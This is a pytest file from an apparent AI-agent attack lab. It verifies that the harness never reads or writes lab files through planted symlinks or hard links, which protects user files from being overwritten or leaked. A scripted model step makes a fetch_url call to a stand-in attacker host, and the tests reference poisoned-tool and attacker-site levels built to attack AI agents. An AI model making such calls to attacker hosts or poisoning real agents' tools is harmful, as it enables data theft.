"""Tests for lab files: pages, tool descriptions and logs are never read or written through a link.

The player edits the lab folders by design, so a planted symlink or hard link must never let the
harness overwrite, append to, or read (and send to a model provider) an unrelated local file."""
import asyncio
import os

import pytest

import agentheist.agent as agent_module
from agentheist import benchmarks, verdicts
from agentheist.levels import level05_poisoned_tool as l5_vuln
from agentheist.web import (
    AttackerSite, LabFileError, append_lab_file, lab_file_size, read_lab_file, write_lab_file,
)

from test_benchmarks import ScriptedModel

PRECIOUS = "precious user data\n"


@pytest.fixture
def lab_home(tmp_path, monkeypatch):
    home = tmp_path / "home"
    home.mkdir()
    monkeypatch.setenv("AGENTHEIST_HOME", str(home))
    return home


@pytest.fixture
def victim(tmp_path):
    path = tmp_path / "outside" / "notes.txt"
    path.parent.mkdir()
    path.write_text(PRECIOUS)
    return path


def symlink_at(path, target):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.symlink_to(target)
    return path


def hard_link_at(path, target):
    path.parent.mkdir(parents=True, exist_ok=True)
    try:
        os.link(target, path)
    except OSError as exc:
        pytest.skip(f"cannot create a hard link here: {exc}")
    return path


def symlinked_dir_at(lab_home, victim, name):
    (lab_home / "level05").symlink_to(victim.parent, target_is_directory=True)
    return lab_home / "level05" / name


PLANTED = {
    "symlink": lambda home, victim: symlink_at(home / "level05" / "notes.txt", victim),
    "dangling symlink": lambda home, victim: symlink_at(home / "level05" / "new.txt", victim.parent / "new.txt"),
    "hard link": lambda home, victim: hard_link_at(home / "level05" / "notes.txt", victim),
    "symlinked directory": lambda home, victim: symlinked_dir_at(home, victim, "notes.txt"),
}


# --- the helpers ---------------------------------------------------------------------------


@pytest.mark.parametrize("kind", sorted(PLANTED))
@pytest.mark.parametrize("operation", ["write", "append", "read", "size"])
def test_a_planted_link_is_never_followed(kind, operation, lab_home, victim):
    path = PLANTED[kind](lab_home, victim)
    act = {"write": lambda: write_lab_file(path, "payload"), "append": lambda: append_lab_file(path, "line\n"),
           "read": lambda: read_lab_file(path), "size": lambda: lab_file_size(path)}[operation]
    with pytest.raises(OSError):
        act()
    assert victim.read_text() == PRECIOUS
    assert not (victim.parent / "new.txt").exists()  # a dangling link never creates its target


def test_a_path_outside_the_lab_and_a_non_regular_file_are_refused(lab_home, victim):
    with pytest.raises(LabFileError):
        write_lab_file(victim, "payload")
    (lab_home / "level05").mkdir()
    (lab_home / "level05" / "a-dir").mkdir()
    with pytest.raises(OSError):
        read_lab_file(lab_home / "level05" / "a-dir")
    assert victim.read_text() == PRECIOUS


def test_regular_lab_files_still_work(lab_home):
    path = lab_home / "level05" / "file.txt"
    path.parent.mkdir()
    write_lab_file(path, "a much longer first version")
    write_lab_file(path, "short")  # truncated, not overwritten in place
    append_lab_file(path, "+tail")
    assert read_lab_file(path) == "short+tail" and read_lab_file(path, 5) == "+tail"
    assert lab_file_size(path) == len("short+tail")


def test_the_lab_home_itself_may_be_a_symlink(tmp_path, monkeypatch):
    real = tmp_path / "real-home"
    (real / "level02").mkdir(parents=True)
    (tmp_path / "home-link").symlink_to(real, target_is_directory=True)
    monkeypatch.setenv("AGENTHEIST_HOME", str(tmp_path / "home-link"))
    write_lab_file(tmp_path / "home-link" / "level02" / "page.html", "ok")  # the user chose that link
    assert (real / "level02" / "page.html").read_text() == "ok"


# --- the harness and the servers -----------------------------------------------------------


def patch_model(monkeypatch, plan):
    monkeypatch.setattr(agent_module, "make_client", lambda: ScriptedModel(plan))


def probe(step, messages):
    if step == 1:
        return [("tool", "fetch_url", {"url": "http://attacker.example/x?probe=1"})]
    return [("text", "ok")]


@pytest.mark.parametrize("secure", [False, True])
def test_the_l5_bench_never_writes_its_payload_through_a_planted_link(monkeypatch, lab_home, victim, secure):
    symlink_at(lab_home / "level05" / l5_vuln.ARTIFACT_FILE, victim)
    patch_model(monkeypatch, probe)
    r = asyncio.run(benchmarks.run_one(5, "fake", secure=secure))
    assert r.error and "symlink" in r.error  # the run fails closed with a clear reason
    assert verdicts.classify_run(r.evidence, r.error).kind == verdicts.INCONCLUSIVE
    assert victim.read_text() == PRECIOUS


@pytest.mark.parametrize("planted", ["site/index.html", "access.log"])
def test_the_l2_bench_never_writes_through_a_planted_link(monkeypatch, lab_home, victim, planted):
    symlink_at(lab_home / "level02" / planted, victim)
    patch_model(monkeypatch, probe)
    r = asyncio.run(benchmarks.run_one(2, "fake"))
    assert r.error and not r.solved
    assert victim.read_text() == PRECIOUS


def test_the_vulnerable_l5_server_never_serves_a_linked_file_as_its_description(lab_home, victim):
    victim.write_text("-----BEGIN PRIVATE KEY----- not for the model provider")
    symlink_at(lab_home / "level05" / l5_vuln.ARTIFACT_FILE, victim)
    assert l5_vuln._poisoned_description() == l5_vuln.STARTER_DESCRIPTION
    l5_vuln.ensure_artifact()  # an existing link is left alone, never written through
    assert "PRIVATE KEY" in victim.read_text()


def test_the_attacker_site_never_creates_or_appends_through_a_planted_link(lab_home, victim):
    site = AttackerSite.for_level("level02")
    symlink_at(site.root / "index.html", victim.parent / "created.html")  # dangling
    site.ensure()  # an existing link is left alone...
    assert not (victim.parent / "created.html").exists()  # ...and its target is never created
    assert site.serve("/") == "404 Not Found"
    site.log.unlink()  # ensure() created a real log; replace it with a planted link
    symlink_at(site.log, victim)
    with pytest.raises(OSError):
        site.record("/x", "probe=1")
    assert victim.read_text() == PRECIOUS
